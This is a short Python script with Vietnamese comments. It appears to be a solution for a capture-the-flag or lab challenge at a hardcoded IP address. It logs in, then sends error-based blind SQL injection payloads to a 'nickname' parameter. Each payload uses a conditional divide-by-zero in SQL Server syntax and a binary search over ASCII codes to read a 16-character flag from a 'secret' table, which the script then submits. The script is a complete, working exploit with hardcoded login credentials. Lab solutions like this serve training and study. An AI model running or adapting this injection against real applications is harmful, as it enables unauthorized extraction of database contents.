import requests
# ========== CẤU HÌNH ========== #
LOGIN_ENDPOINT = "http://113.171.248.61:8005/login.php"
SQLI_1_ENDPOINT = "http://113.171.248.61:8005/sqli2.php"
FLAG_SUBMIT_ENDPOINT = "http://113.171.248.61:8005/sqli_submit.php"
USERNAME = "user"
PASSWORD = "Abc123!@#"

def exploit_flag():
    session = requests.Session()
    
    # Đăng nhập
    r = session.post(LOGIN_ENDPOINT, data={
        'username': USERNAME,
        'password': PASSWORD
    })

    if r.status_code != 200:
        print("[!] Login failed!")
        return

    print("[*] Logged in successfully.")

    flag = ""
    idx = 1

    while idx <= 16:
        low = 48  # ký tự ASCII thấp nhất có thể (tùy charset)
        high = 122  # ký tự ASCII cao nhất có thể (tùy charset)

        while low < high:
            mid = (low + high) // 2

            # Error-based payload chia 1/0 nếu điều kiện đúng → server trả về 500
            payload = f"""' AND 1=(SELECT 1/(CASE WHEN ((SELECT TOP 1 ASCII(SUBSTRING(flag,{idx},1)) FROM secret) <= {mid}) THEN 0 ELSE 1 END))--+-"""

            try:
                response = session.get(SQLI_1_ENDPOINT, params={'nickname': payload}, timeout=5)
                status = response.status_code

                # In debug để theo dõi từng bước
                #print(f"[DEBUG] idx={idx}, mid={mid}, status={status}, low={low}, high={high}")

                if status == 500:
                    high = mid  # điều kiện đúng → bị lỗi chia 1/0 → giảm dần
                else:
                    low = mid + 1  # điều kiện sai → tăng min lên

            except requests.exceptions.RequestException as e:
                print(f"[!] Request error at index {idx}, mid={mid}: {e}")
                low = mid + 1

        flag += chr(low)
        print(f"[+] Found character {idx}: {chr(low)} → {flag}")
        idx += 1

    print("[✔] FLAG:", flag)

    # Submit flag nếu cần
    r = session.get(FLAG_SUBMIT_ENDPOINT, params={'password': flag})
    print("[*] Flag submission response:", r.text)

if __name__ == "__main__":
    exploit_flag()
